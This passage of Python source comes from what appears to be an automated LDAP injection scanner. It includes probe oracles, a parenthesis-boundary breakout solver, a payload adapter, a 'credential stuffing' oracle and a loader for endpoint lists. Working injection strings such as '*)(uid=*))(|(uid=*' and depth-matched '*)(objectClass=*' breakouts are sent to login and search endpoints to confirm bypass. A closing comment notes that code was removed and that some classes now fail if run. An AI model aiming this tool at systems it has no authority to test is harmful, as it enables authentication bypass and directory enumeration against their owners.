                                            self._cfg.deterministic_suffix)
            resp_t  = self._client.send_endpoint(ep, data_t, phase="verification")

            # FALSE probe for this attr
            false_pl = f"*({attr}=\x00NOMATCH__agent389__x00)"
            data_f   = build_injection_data(ep, param, false_pl,
                                             self._cfg.deterministic_suffix)
            resp_f   = self._client.send_endpoint(ep, data_f, phase="verification")

            if resp_t is None or resp_f is None:
                continue

            len_t = len(resp_t.text or "")
            len_f = len(resp_f.text or "")

            # TRUE fires if len_t > baseline AND len_f ≈ baseline
            if abs(len_t - blen) > 40 and abs(len_f - blen) < 30:
                confirmed_attrs.append(attr)
                result["confidence"] = min(result["confidence"] + 20, 100)

        if confirmed_attrs:
            # Infer most likely filter template
            if "uid" in confirmed_attrs and "userPrincipalName" not in confirmed_attrs:
                result["inferred_filter"] = f"(&(uid=INPUT)(objectClass=person))"
            elif "sAMAccountName" in confirmed_attrs:
                result["inferred_filter"] = f"(&(sAMAccountName=INPUT)(objectClass=user))"
            elif "mail" in confirmed_attrs:
                result["inferred_filter"] = f"(&(mail=INPUT)(objectClass=inetOrgPerson))"
            else:
                attrs_str = ")(|".join(f"({a}=INPUT)" for a in confirmed_attrs[:3])
                result["inferred_filter"] = f"(&({attrs_str}))"
            result["injectable_attrs"] = confirmed_attrs

        return result


class ParenthesisBoundarySolver:
    """
    Dynamically maps the parenthesis structure and escaping boundary of target query.
    Probes parameters with increasing levels of closing parentheses to find where
    the query remains syntactically valid and stable.
    """
    def __init__(self, client: "HTTPClient", cfg: "ScanConfig", budget: "AdaptiveBudgetManager"):
        self._client = client
        self._cfg = cfg
        self._budget = budget

    def solve(self, ep: Endpoint, param: str, baseline: Baseline) -> Dict[str, Any]:
        """
        Drives boundary breakout detection.
        Returns dict: { 'prefix': str, 'suffix': str, 'depth': int, 'solved': bool }
        """
        result = {'prefix': '', 'suffix': '', 'depth': 0, 'solved': False}
        if not self._budget.acquire_for_phase("verification"):
            return result

        # Test templates for matching structural balanced queries
        # Each candidate is: (prefix, suffix, depth)
        candidates = [
            ("*", "", 0),
            ("*(objectClass=*", ")", 1),
            ("*)(objectClass=*", "))", 2),
            ("*))(|(objectClass=*", ")))", 3),
            ("*)))(|(objectClass=*", "))))", 4),
        ]

        blen = len(baseline.body or "")
        best_depth = -1
        min_diff = 1.0
        
        for prefix, suffix, depth in candidates:
            if not self._budget.acquire_for_phase("verification"):
                break
                
            test_val = prefix + suffix
            data = build_injection_data(ep, param, test_val, self._cfg.deterministic_suffix)
            resp = self._client.send_endpoint(ep, data, phase="verification")
            if resp is None:
                continue
                
            body = resp.text or ""
            diff = sim_delta(baseline.body, body)
            
            # Check for error indicators (avoid queries that break syntax)
            has_error = (resp.status_code >= 500 or 
                         LDAP_ERRORS_RE.search(body) or 
                         LDAP_ERRORS_LOW_RE.search(body))
            
            # If query is stable and syntax matches backend structure
            if not has_error and diff < min_diff:
                min_diff = diff
                best_depth = depth
                result['prefix'] = prefix
                result['suffix'] = suffix
                result['depth'] = depth
                result['solved'] = True

        if result['solved']:
            verbose(f"  [ParenthesisBoundarySolver] Solved {ep.url}:{param} depth={best_depth} prefix={result['prefix']!r} suffix={result['suffix']!r}")
        return result


def adapt_payload_to_boundary(payload_raw: str, boundary: Dict[str, Any]) -> str:
    """
    Dynamically reformats structural parts of an LDAP payload to match
    the query boundary depth.
    """
    if not boundary or not boundary.get('solved'):
        return payload_raw
    depth = boundary.get('depth', 0)
    if depth == 0:
        return payload_raw
    
    # Check for common structural signatures and balance them to depth D
    if "uid=*" in payload_raw:
        return "*" + ")" * depth + "(|(uid=*))"
    if "objectClass=*" in payload_raw:
        return "*" + ")" * depth + "(|(objectClass=*))"
    if "admin" in payload_raw:
        return "admin" + ")" * depth + "(|(objectClass=*))"
        
    # Fallback wrapping using solved prefix and suffix
    clean_val = payload_raw.replace("*", "").replace("(", "").replace(")", "").replace("|", "").replace("&", "")
    return boundary['prefix'] + clean_val + boundary['suffix']


class CredentialStuffingOracle:
    """
    V14 — Idea #4: Maintain 5 known-invalid credentials + 1 LDAP injection credential.
    If injection credential returns different response class → LDAP backend confirmed.
    Works without any error disclosure.
    """
    _KNOWN_INVALID = [
        ("invalid_user_agent389_1", "wrong_pass_agent389_1"),
        ("invalid_user_agent389_2", "wrong_pass_agent389_2"),
        ("invalid_user_agent389_3", "wrong_pass_agent389_3"),
        ("__nobody__",           "nopassword1234"),
        ("zzz_no_such_user",     "zzz_no_such_pass"),
    ]
    _INJECTION_CRED = ("*)(uid=*))(|(uid=*", "any_password")

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def probe(self, ep: "Endpoint",
              user_param: str, pass_param: str) -> Dict[str, Any]:
        """
        Returns dict: { ldap_backend_confirmed, response_classes, injection_class }
        """
        result = {"ldap_backend_confirmed": False,
                  "response_classes": [], "injection_class": ""}

        # Record response classes for known-invalid credentials
        invalid_classes: List[str] = []
        for u, p in self._KNOWN_INVALID[:3]:
            data = {user_param: u, pass_param: p}
            for param in ep.params:
                if param not in (user_param, pass_param):
                    data[param] = safe_val(param)
            resp = self._client.send_endpoint(ep, data, phase="tier0")
            if resp:
                invalid_classes.append(classify_baseline_response(resp))

        # Send injection credential
        inj_u, inj_p = self._INJECTION_CRED
        inj_data = {user_param: inj_u, pass_param: inj_p}
        for param in ep.params:
            if param not in (user_param, pass_param):
                inj_data[param] = safe_val(param)
        inj_resp = self._client.send_endpoint(ep, inj_data, phase="tier0")

        if inj_resp:
            inj_class = classify_baseline_response(inj_resp)
            result["injection_class"] = inj_class
            result["response_classes"] = invalid_classes
            # If injection credential produced a DIFFERENT class → LDAP backend
            if invalid_classes and inj_class not in invalid_classes:
                result["ldap_backend_confirmed"] = True
                info(f"  [CredStuffingOracle] LDAP backend confirmed: "
                     f"injection class={inj_class} vs invalid={set(invalid_classes)}")

        return result


class ExternalEndpointLoader:
    """
    V10 — Ported from HELLHOUND CMDinj _load_crawl_import().

    Accepted formats (same as CMDinj):
      A) Object with 'endpoints' array (preferred Hellhound Spider output):
         { "target": "http://...", "endpoints": [{url, method, params,...}] }

      B) Bare array:
         [ {url, method, params}, ... ]

      C) Flat {label: path/url} dict:
         { "target": "http://...", "login": "/login", "search": "/api/search" }

      D) OpenAPI-lite paths:
         { "paths": { "/login": { "post": { "parameters": [...] } } } }

    Normalization per entry (mirrors CMDinj logic):
      - URL: resolve relative paths against target; skip static assets, media
        paths, 404 entries
      - Method: list or string → single uppercase; PUT/PATCH/DELETE → POST
      - Params: dict (flat or bucketed), list of dicts/strings, query-string,
        body (url-encoded or JSON), response_body JSON key chase
      - Hidden fields: hidden_params dict
      - Source label: Hellhound Spider list → mapped string
      - Dedup: same (norm_url, method) → merge params

    Fatal exit (sys.exit 1) when:
      - File not found
      - JSON parse error
      - No endpoints extracted after normalization
    """

    def __init__(self, cfg: "ScanConfig"):
        self._cfg = cfg

    # ── Public ────────────────────────────────────────────────────────────────

    def load(self) -> List["Endpoint"]:
        """
        Load, normalize and return Endpoint list.
        Fatal sys.exit(1) if file missing, parse error, or zero valid entries.
        Returns empty list only when endpoints_file is None (no --endpoints).
        """
        ep_file = self._cfg.endpoints_file
        if not ep_file:
            return []

        resolved = self._resolve_path(ep_file)
        if resolved is None:
            tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} --endpoints: file not found: {ep_file!r}")
            tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} Searched: cwd={os.getcwd()!r}, "
                   f"script={os.path.dirname(os.path.abspath(globals().get("__file__", sys.argv[0])))!r}, "
                   f"output_dir={self._cfg.output_dir!r}")
            sys.exit(1)

        # ── Read + parse ────────────────────────────────────────────────────
        try:
            with open(resolved, encoding="utf-8") as fh:
                raw_text = fh.read().strip()
            if not raw_text:
                tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} --endpoints: file is empty: {resolved}")
                sys.exit(1)
            raw = json.loads(raw_text)
        except json.JSONDecodeError as exc:
            tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} --endpoints: JSON parse error "
                   f"at line {exc.lineno} col {exc.colno}: {exc.msg}")
            tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} File: {resolved}")
            sys.exit(1)
        except OSError as exc:
            tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} --endpoints: cannot open file: {exc}")
            sys.exit(1)

        # ── Determine format + extract raw_entries ──────────────────────────
        target_url: Optional[str] = self._cfg.target
        raw_entries: List[Any]    = []

        if isinstance(raw, list):
            # Format B — bare array
            raw_entries = raw

        elif isinstance(raw, dict):
            target_url = (raw.get("target") or raw.get("base_url")
                          or raw.get("url") or self._cfg.target)
            entries = (raw.get("endpoints") or raw.get("urls")
                       or raw.get("results") or raw.get("items"))

            if entries and isinstance(entries, list):
                # Format A — preferred
                raw_entries = entries

            elif "paths" in raw and isinstance(raw["paths"], dict):
                # Format D — OpenAPI-lite
                for path_str, methods in raw["paths"].items():
                    if not isinstance(methods, dict):
                        continue
                    for method_key, details in methods.items():
                        if method_key.upper() not in ("GET","POST","PUT","PATCH","DELETE","HEAD"):
                            continue
                        params: Dict[str,str] = {}
                        if isinstance(details, dict):
                            for p in details.get("parameters", []):
                                if isinstance(p, dict) and "name" in p:
                                    params[p["name"]] = str(p.get("example","") or "")
                        base = (target_url or "").rstrip("/")
                        raw_entries.append({
                            "url":    base + path_str,
                            "method": method_key.upper(),
                            "params": params,
                            "source": "openapi",
                        })

            else:
                # Format C — flat {label: path} dict
                for _k, _v in raw.items():
                    if _k in ("target","base_url","url","meta","info","version","scan_id"):
                        continue
                    if isinstance(_v, str) and (_v.startswith("/") or _v.startswith("http")):
                        raw_entries.append({"url": _v, "_label": _k})
                    elif isinstance(_v, dict) and "url" in _v:
                        raw_entries.append(_v)

        if not raw_entries:
            tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} --endpoints: no endpoints found in the JSON file.")
            tprint(f"  {color('[INFO]',  C.BCYAN)} Expected: {{\"endpoints\":[{{\"url\":\"...\",\"method\":\"GET\",...}}]}} or a bare array.")
            sys.exit(1)

        # ── Infer target from first absolute URL if still unknown ───────────
        if not target_url:
            for _e in raw_entries:
                _u = (_e.get("url") or "") if isinstance(_e, dict) else ""
                if _u.startswith("http"):
                    _p = urlparse(_u)
                    target_url = f"{_p.scheme}://{_p.netloc}"
                    break

        # ── Report header ───────────────────────────────────────────────────
        phase_summary_box(
            "EXTERNAL ENDPOINT LOADER  [CMDinj-port]",
            [
                ("File",        resolved),
                ("Size",        f"{os.path.getsize(resolved):,} bytes"),
                ("Entries raw", str(len(raw_entries))),
                ("Target",      target_url or "inferred"),
                ("Mode",        "Direct — skip crawl phase"),
            ],
            col=C.BMAGENTA,
        )

        # ── Normalize each entry ─────────────────────────────────────────────
        normalized: List[Dict[str,Any]] = []
        seen_norm:  Dict[Tuple,int]     = {}

        for _raw_ep in raw_entries:
            result = self._normalize_entry(_raw_ep, target_url)
            if result is None:
                continue
            _url_c, _method, _params, _hidden, _source, _priority, _ldap_prob = result

            # Dedup: same (norm_url, method) → merge params (CMDinj pattern)
            _nk = (self._norm_url(_url_c), _method)
            if _nk in seen_norm:
                _ex = normalized[seen_norm[_nk]]
                for _pk, _pv in _params.items():
                    _ex["params"].setdefault(_pk, _pv)
                for _pk in _priority:
                    if _pk not in _ex["priority_params"]:
                        _ex["priority_params"].append(_pk)
            else:
                seen_norm[_nk] = len(normalized)
                normalized.append({
                    "url":            _url_c,
                    "method":         _method,
                    "params":         _params,
                    "hidden":         _hidden,
                    "source":         _source,
                    "priority_params":_priority,
                    "ldap_prob":      _ldap_prob,
                })

        if not normalized:
            tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} --endpoints: "
                   f"all {len(raw_entries)} entries were filtered out "
                   f"(404s, static assets, no valid URLs).")
            tprint(f"  {color('[FATAL]', C.BRED+C.BOLD)} "
                   f"Cannot continue without endpoints. Exiting.")
            sys.exit(1)

        # ── Convert to Endpoint objects ─────────────────────────────────────
        eps: List[Endpoint] = []
        for nd in normalized:
            ep = Endpoint(
                url            = nd["url"],
                method         = nd["method"],
                params         = list(nd["params"].keys()),
                source         = nd["source"],
                default_params = nd["params"],
                use_json       = False,
                ldap_prob      = nd["ldap_prob"],
            )
            eps.append(ep)
            vprint(f"[Loader] {nd['method']} {nd['url']}  params={list(nd['params'].keys())[:6]}")

        phase_summary_box(
            "LOADER RESULT",
            [
                ("Raw entries",      len(raw_entries)),
                ("Valid endpoints",  color(str(len(eps)), C.BGREEN+C.BOLD)),
                ("Filtered out",     str(len(raw_entries) - len(normalized))),
                ("Source",           "external-json"),
            ],
            col=C.BMAGENTA,
        )

        return eps

    # ── Private helpers ───────────────────────────────────────────────────────

    def _resolve_path(self, filename: str) -> Optional[str]:
        """Multi-strategy path resolution (V9 logic kept)."""
        for candidate in [
            filename,
            os.path.join(os.getcwd(),  os.path.basename(filename)),
            os.path.join(os.path.dirname(os.path.abspath(globals().get("__file__", sys.argv[0]))), os.path.basename(filename)),
            os.path.join(self._cfg.output_dir, os.path.basename(filename)),
        ]:
            c = os.path.realpath(candidate)
            if os.path.isfile(c):
                return c
        return None

    @staticmethod
    def _norm_url(url: str) -> str:
        """Normalise URL for dedup: strip IDs/UUIDs from path segments."""
        _UUID = re.compile(r'^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$', re.I)
        p = urlparse(url)
        segs = p.path.split("/")
        normed = "/".join("{id}" if (s.isdigit() or bool(_UUID.match(s))) else s for s in segs)
        return normed

    def _normalize_entry(
        self,
        _raw_ep: Any,
        target_url: Optional[str],
    ) -> Optional[Tuple]:
        """
        Normalize one raw entry dict into (url, method, params, hidden, source,
        priority_params, ldap_prob).  Returns None to skip this entry.

        Mirrors CMDinj _load_crawl_import() normalization block:
          Step 0 – URL + static/media filter
          Step 1 – Method
          Step 2 – Status skip (404/410/400)
          Step 3 – Source label
          Step 4 – Params (dict/list/qs/body/response_body)
          Step 5 – Hidden fields
          Step 6 – Fallback params
        """
        if not isinstance(_raw_ep, dict):
            return None

        # ── Step 0: URL ──────────────────────────────────────────────────────
        _url = (_raw_ep.get("url") or _raw_ep.get("endpoint")
                or _raw_ep.get("path") or "").strip()
        if not _url:
            return None
        if not _url.startswith("http"):
            _base = (target_url or self._cfg.target).rstrip("/")
            _url  = _base + ("" if _url.startswith("/") else "/") + _url.lstrip("/")

        _ep_path = urlparse(_url).path
        if _STATIC_EXT_LOADER.search(_ep_path):
            return None
        if _MEDIA_PATH_LOADER.search(_ep_path):
            return None
        if _SKIP_PATHS_LOADER.search(_ep_path):
            return None

        # Clean URL — strip query string (params extracted separately below)
        _parsed_url = urlparse(_url)
        _url_clean  = urlunparse(_parsed_url._replace(query="", fragment=""))

        # ── Step 1: Method ───────────────────────────────────────────────────
        _raw_method = _raw_ep.get("method") or _raw_ep.get("methods") or "GET"
        if isinstance(_raw_method, list):
            _raw_method = _raw_method[0] if _raw_method else "GET"
        _method = str(_raw_method).upper().strip()
        if _method not in ("GET","POST","PUT","PATCH","DELETE","HEAD","OPTIONS"):
            _method = "GET"
        # CMDinj: normalise PUT/PATCH/DELETE → POST for injection
        if _method in ("PUT","PATCH","DELETE"):
            _method = "POST"

        # ── Step 2: Skip 404/410/400 ─────────────────────────────────────────
        _raw_status = (_raw_ep.get("observed_status") or
                       _raw_ep.get("response_status") or
                       _raw_ep.get("status_code") or [])
        if isinstance(_raw_status, list):
            _raw_status = _raw_status[0] if _raw_status else 0
        _status = int(_raw_status) if _raw_status else 0
        _baseline = _raw_ep.get("baseline") or {}
        if not _status and isinstance(_baseline, dict):
            _status = int(_baseline.get("status") or 0)
        if _status in (404, 410, 400):
            return None

        # ── Step 3: Source label ─────────────────────────────────────────────
        _raw_src = _raw_ep.get("source") or "external"
        if isinstance(_raw_src, list):
            _SRC_MAP = {
                "JS_Analysis":         "js:inline",
                "JSON_Response":       "chained_path_d1",
                "JSON_Path":           "chained_path_d1",
                "Robots_Disallow":     "discovery_file",
                "Form":                "form@import",
                "HTML(Form_Action)":   "form@import",
                "HTML(HTML_Link)":     "chained_path_d2",
                "HTML(Robots_Disallow)":"discovery_file",
                "HTML(Seed)":          "path_probe",
            }
            _SRC_PRI = {"chained_path_d1":5,"js:inline":4,"discovery_file":3,
                        "chained_path_d2":2,"form@import":1,"path_probe":0}
            _mapped = [_SRC_MAP.get(s,"external") for s in _raw_src]
            _source = max(_mapped, key=lambda s: _SRC_PRI.get(s, -1))
        else:
            _source = str(_raw_src) if _raw_src else "external"

        # ── Step 4: Params ───────────────────────────────────────────────────
        params:          Dict[str,str] = {}
        priority_params: List[str]     = []

        # 4a. Explicit params field
        _ep_params = _raw_ep.get("params") or _raw_ep.get("parameters") or {}
        if isinstance(_ep_params, dict):
            # Check for Hellhound Spider bucketed format
            _is_bucketed = bool(_ep_params) and all(isinstance(v, list) for v in _ep_params.values())
            if _is_bucketed:
                _BUCKET_ORDER = ["runtime","openapi","js","form","query"]
                for _bucket in _BUCKET_ORDER + [b for b in _ep_params if b not in _BUCKET_ORDER]:
                    for _pname in (_ep_params.get(_bucket) or []):
                        _pk = str(_pname).strip()
                        if _pk and _pk not in params:
                            params[_pk] = "test"
                            if _HIGH_RISK_LDAP_LOADER.search(_pk):
                                priority_params.append(_pk)
            else:
                # Flat {name: value} dict
                for _pk, _pv in _ep_params.items():
                    _pk = str(_pk).strip()
                    if _pk:
                        params[_pk] = str(_pv) if _pv is not None else ""
                        if _HIGH_RISK_LDAP_LOADER.search(_pk):
                            priority_params.append(_pk)

        elif isinstance(_ep_params, list):
            for _item in _ep_params:
                if isinstance(_item, dict):
                    _pk = str(_item.get("name") or _item.get("key") or "")
                    _pv = str(_item.get("value") or _item.get("default") or _item.get("example") or "")
                    if _pk and _pk not in params:
                        params[_pk] = _pv
                        if _HIGH_RISK_LDAP_LOADER.search(_pk):
                            priority_params.append(_pk)
                elif isinstance(_item, str) and _item.strip():
                    _pk = _item.strip()
                    if _pk not in params:
                        params[_pk] = ""
                        if _HIGH_RISK_LDAP_LOADER.search(_pk):
                            priority_params.append(_pk)

        # 4b. Query-string params from URL
        for _pk, _pv_list in parse_qs(_parsed_url.query, keep_blank_values=True).items():
            if _pk not in params:
                params[_pk] = _pv_list[0] if _pv_list else ""
                if _HIGH_RISK_LDAP_LOADER.search(_pk):
                    priority_params.append(_pk)

        # 4c. Body fields (POST form or JSON body)
        _body_raw = _raw_ep.get("body") or _raw_ep.get("request_body") or ""
        _ct = ((_raw_ep.get("content_type") or
                (_raw_ep.get("headers") or {}).get("Content-Type","") or
                (_raw_ep.get("headers") or {}).get("content-type","")) or "").lower()
        if _body_raw:
            if "json" in _ct or (isinstance(_body_raw, str)
                                  and _body_raw.lstrip().startswith(("{","["))):
                try:
                    _bd = json.loads(_body_raw) if isinstance(_body_raw, str) else _body_raw
                    if isinstance(_bd, dict):
                        for _pk, _pv in _bd.items():
                            if str(_pk) not in params:
                                params[str(_pk)] = str(_pv) if _pv is not None else ""
                                if _HIGH_RISK_LDAP_LOADER.search(str(_pk)):
                                    priority_params.append(str(_pk))
                except Exception:
                    pass
            else:
                for _pk, _pv_list in parse_qs(
                        _body_raw if isinstance(_body_raw, str) else "",
                        keep_blank_values=True).items():
                    if _pk not in params:
                        params[_pk] = _pv_list[0] if _pv_list else ""
                        if _HIGH_RISK_LDAP_LOADER.search(_pk):
                            priority_params.append(_pk)

        # 4d. response_body JSON key chase (CMDinj Inst pattern)
        _resp_body = (_raw_ep.get("response_body") or _raw_ep.get("response") or "")
        if _resp_body and isinstance(_resp_body, str):
            _LDAP_RESP_KEYS = re.compile(
                r"^(?:user|uid|login|username|filter|query|search|dn|cn|ou|dc|"
                r"member|group|role|directory|credential|account|principal)$", re.I)
            try:
                _rd = json.loads(_resp_body)
                def _walk_resp(node: Any) -> None:
                    if isinstance(node, dict):
                        for _rk, _rv in node.items():
                            if _LDAP_RESP_KEYS.match(str(_rk)) and str(_rk) not in params:
                                params[str(_rk)] = "test"
                                priority_params.append(str(_rk))
                            _walk_resp(_rv)
                    elif isinstance(node, list):
                        for _ri in node: _walk_resp(_ri)
                _walk_resp(_rd)
            except Exception:
                pass

        # ── Step 5: Hidden fields ─────────────────────────────────────────────
        _hidden_raw = _raw_ep.get("hidden") or _raw_ep.get("hidden_params") or {}
        _hidden: Dict[str,str] = {}
        if isinstance(_hidden_raw, dict):
            _hidden = {str(k): str(v) for k, v in _hidden_raw.items()}

        # ── Step 6: LDAP-specific fallback params if nothing found ────────────
        if not params:
            _path_segs = [s.lower() for s in _parsed_url.path.split("/") if s]
            _HINT_MAP = {
                "login":    ["username","password","user","uid","dn"],
                "search":   ["filter","query","q","cn","ou","dc"],
                "auth":     ["username","password","user","uid"],
                "ldap":     ["filter","dn","base","scope"],
                "user":     ["uid","username","user","sAMAccountName"],
                "profile":  ["user","uid","cn","dn"],
                "directory":["filter","dn","base","cn"],
                "api":      ["filter","query","q","user"],
            }
            for _seg in _path_segs:
                if _seg in _HINT_MAP:
                    for _h in _HINT_MAP[_seg]:
                        if _h not in params:
                            params[_h] = ""
                            priority_params.append(_h)
            if not params:
                params = {"username": "", "filter": "", "query": ""}

        # ── Step 7: LDAP probability score ────────────────────────────────────
        _ldap_prob = int(_raw_ep.get("ldap_prob") or _raw_ep.get("priority") or 0)
        if not _ldap_prob:
            high_params = [p for p in params if _HIGH_RISK_LDAP_LOADER.search(p)]
            _ldap_prob = min(10 + len(high_params) * 15, 90)

        return _url_clean, _method, params, _hidden, _source, priority_params, _ldap_prob


# ═══════════════════════════════════════════════════════════════════════════════
# §20  SCAN ORCHESTRATOR — Main pipeline coordination
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 1373 lines -- class ScanOrchestrator superseded by core/agent.py (Agent389Orchestrator)]



# =============================================================================
# This file's old CLI (argparse-based _parse_args/main()) is removed: it
# built a ScanConfig and ran a ScanOrchestrator, both removed above as
# superseded by core/models.py / core/agent.py. The real, tested entry
# point is now main.py (python3 main.py --target <url>) or the installed
# `agent389` console script (core/__main__.py), per
# Agent389_IMPLEMENTATION_FINAL.md and the "decompose the monolith" work
# tracked in this conversation. (The actual __main__ deprecation guard that
# fires on a direct run lives near the top of this file, right after the
# one statement that must precede it -- `from __future__ import annotations`
# -- so it executes before any of the class bodies below it, some of which
# now raise NameError if actually reached.)
